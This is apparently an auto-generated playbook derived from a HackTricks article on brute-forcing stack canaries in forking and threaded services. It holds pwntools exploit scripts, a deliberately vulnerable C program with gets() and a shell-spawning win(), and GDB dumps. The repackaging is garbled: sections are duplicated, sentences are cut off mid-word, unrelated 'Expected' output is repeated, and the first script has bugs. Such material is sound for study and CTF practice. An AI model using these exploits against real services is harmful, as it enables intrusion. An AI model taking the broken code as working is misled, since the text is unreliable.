# BF Forked & Threaded Stack Canaries

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-18A4A8EEA4BFDC14`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/common-binary-protections-and-bypasses/stack-canaries/bf-forked-stack-canaries.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/common-binary-protections-and-bypasses/stack-canaries/bf-forked-stack-canaries.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

The best way to bypass a simple canary is if the binary is a program forking child processes every time you establish a new connection with it (network service), because every time you connect to it the same canary will be used. Then, the best way to bypass the canary is just to brute-force it char by char, and you can figure out if the guessed canary byte was correct checking if the program has crashed or continues its regular flow. In this example the function brute-forces an 8 Bytes canary (x64) and distinguish between a correct guessed byte and a bad byte just checking if a response is sent back by the server (another way in other situation could be using a try/except):

## Concept

The best way to bypass a simple canary is if the binary is a program forking child processes every time you establish a new connection with it (network service), because every time you connect to it the same canary will be used. Then, the best way to bypass the canary is just to brute-force it char by char, and you can figure out if the guessed canary byte was correct checking if the program has crashed or continues its regular flow. In this example the function brute-forces an 8 Bytes canary (x64) and distinguish between a correct guessed byte and a bad byte just checking if a response is sent back by the server (another way in other situation could be using a try/except):

## Objective

Reproduce the documented solution for BF Forked & Threaded Stack Canaries and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Example 1
- Example 2
- Example
- Example (command 2)

## Tools

python, pwntools, gdb, checksec

## Phases

### analysis: Example 1

This example is implemented for 64bits but could be easily implemented for 32 bits.

```python
from pwn import *

def connect():
    r = remote("localhost", 8788)

def get_bf(base):
    canary = ""
    guess = 0x0
    base += canary

    while len(canary) < 8:
        while guess != 0xff:
            r = connect()

            r.recvuntil("Username: ")
            r.send(base + chr(guess))

            if "SOME OUTPUT" in r.clean():
                print "Guessed correct byte:", format(guess, '02x')
                canary += chr(guess)
                base += chr(guess)
                guess = 0x0
                r.close()
                break
            else:
                guess += 1
                r.close()

    print "FOUND:\\x" + '\\x'.join("{:02x}".format(ord(c)) for c in canary)
    return base
    
canary_offset = 1176
base = "A" * canary_offset
print("Brute-Forcing canary")
base_canary = get_bf(base) #Get yunk data + canary
CANARY = u64(base_can[len(base_canary)-8:]) #Get the canary
```

### analysis: Example 2

This is implemented for 32 bits, but this could be easily changed to 64bits.\ Also note that for this example the program expected first a byte to indicate the size of the input and the payload.

```python
from pwn import *

# Here is the function to brute force the canary
def breakCanary():
	known_canary = b""
	test_canary = 0x0
	len_bytes_to_read = 0x21
	
	for j in range(0, 4):
		# Iterate up to 0xff times to brute force all posible values for byte
		for test_canary in range(0xff):
			print(f"\rTrying canary: {known_canary} {test_canary.to_bytes(1, 'little')}", end="")
			
			# Send the current input size
			target.send(len_bytes_to_read.to_bytes(1, "little"))

			# Send this iterations canary
			target.send(b"0"*0x20 + known_canary + test_canary.to_bytes(1, "little"))

			# Scan in the output, determine if we have a correct value
			output = target.recvuntil(b"exit.")
			if b"YUM" in output:
				# If we have a correct value, record the canary value, reset the canary value, and move on
				print(" - next byte is: " + hex(test_canary))
				known_canary = known_canary + test_canary.to_bytes(1, "little")
				len_bytes_to_read += 1
				break

	# Return the canary
	return known_canary

# Start the target process
target = process('./feedme')
#gdb.attach(target)

# Brute force the canary
canary = breakCanary()
log.info(f"The canary is: {canary}")
```

### analysis: Example

The following program is vulnerable to Buffer Overflow, but it is compiled with canary: Notice that vuln is called inside a thread. In GDB we can take a look at vuln, specifically, at the point where the program calls gets to read input data: The above represents the address of data, where the program will write user input. The stack canary is found at 0x7ffff7d7ee48 (0x493fdc653a156800), and the return address is at 0x7ffff7d7ee50 (0x00007ffff7e17ac3): Notice that the stack addresses do not bel

```c
#include 
#include 
#include 
#include 

// gcc thread_canary.c -no-pie -l pthread -o thread_canary

void win() {
    execve("/bin/sh", NULL, NULL);
}

void* vuln() {
    char data[0x20];
    gets(data);
}

int main() {
    pthread_t thread;

    pthread_create(&thread, NULL, vuln, NULL);
    pthread_join(thread, NULL);

    return 0;
}
```

**Expected:** gef> vmmap stack
[ Legend:  Code | Heap | Stack | Writable | ReadOnly | None | RWX ]
Start              End                Size               Offset             Perm Path
0x00007ffff7580000 0x00007ffff7d83000 0x0000000000803000 0x0000000000000000 rw-   <-  $rbx, $rsp, $rbp, $rsi, $rdi, $r12
0x00007ffffffde000 0x00007ffffffff000 0x0000000000021000 0x0000000000000000 rw- [stack]  <-  $r9, $r15

### analysis: Example (command 2)

The following program is vulnerable to Buffer Overflow, but it is compiled with canary: Notice that vuln is called inside a thread. In GDB we can take a look at vuln, specifically, at the point where the program calls gets to read input data: The above represents the address of data, where the program will write user input. The stack canary is found at 0x7ffff7d7ee48 (0x493fdc653a156800), and the return address is at 0x7ffff7d7ee50 (0x00007ffff7e17ac3): Notice that the stack addresses do not bel

```bash
gef> break gets
Breakpoint 1 at 0x4010a0
gef> run
...
gef> x/10gx $rdi
0x7ffff7d7ee20: 0x0000000000000000      0x0000000000000000
0x7ffff7d7ee30: 0x0000000000000000      0x0000000000000000
0x7ffff7d7ee40: 0x0000000000000000      0x493fdc653a156800
0x7ffff7d7ee50: 0x0000000000000000      0x00007ffff7e17ac3
0x7ffff7d7ee60: 0x0000000000000000      0x00007ffff7d7f640
```

**Expected:** gef> vmmap stack
[ Legend:  Code | Heap | Stack | Writable | ReadOnly | None | RWX ]
Start              End                Size               Offset             Perm Path
0x00007ffff7580000 0x00007ffff7d83000 0x0000000000803000 0x0000000000000000 rw-   <-  $rbx, $rsp, $rbp, $rsi, $rdi, $r12
0x00007ffffffde000 0x00007ffffffff000 0x0000000000021000 0x0000000000000000 rw- [stack]  <-  $r9, $r15

### analysis: Example (command 3)

The following program is vulnerable to Buffer Overflow, but it is compiled with canary: Notice that vuln is called inside a thread. In GDB we can take a look at vuln, specifically, at the point where the program calls gets to read input data: The above represents the address of data, where the program will write user input. The stack canary is found at 0x7ffff7d7ee48 (0x493fdc653a156800), and the return address is at 0x7ffff7d7ee50 (0x00007ffff7e17ac3): Notice that the stack addresses do not bel

```bash
gef> telescope $rdi 8 -n
0x7ffff7d7ee20|+0x0000|+000: 0x0000000000000000    ->  0xe8ff31fffffe6fe9  <-  retaddr[2]
```

**Expected:** gef> vmmap stack
[ Legend:  Code | Heap | Stack | Writable | ReadOnly | None | RWX ]
Start              End                Size               Offset             Perm Path
0x00007ffff7580000 0x00007ffff7d83000 0x0000000000803000 0x0000000000000000 rw-   <-  $rbx, $rsp, $rbp, $rsi, $rdi, $r12
0x00007ffffffde000 0x00007ffffffff000 0x0000000000021000 0x0000000000000000 rw- [stack]  <-  $r9, $r15

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/common-binary-protections-and-bypasses/stack-canaries/bf-forked-stack-canaries.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/common-binary-protections-and-bypasses/stack-canaries/bf-forked-stack-canaries.md
- Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/reversing-and-exploiting/linux-exploiting-basic-esp/common-binary-protections-and-bypasses/stack-canaries/bf-forked-stack-canaries.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
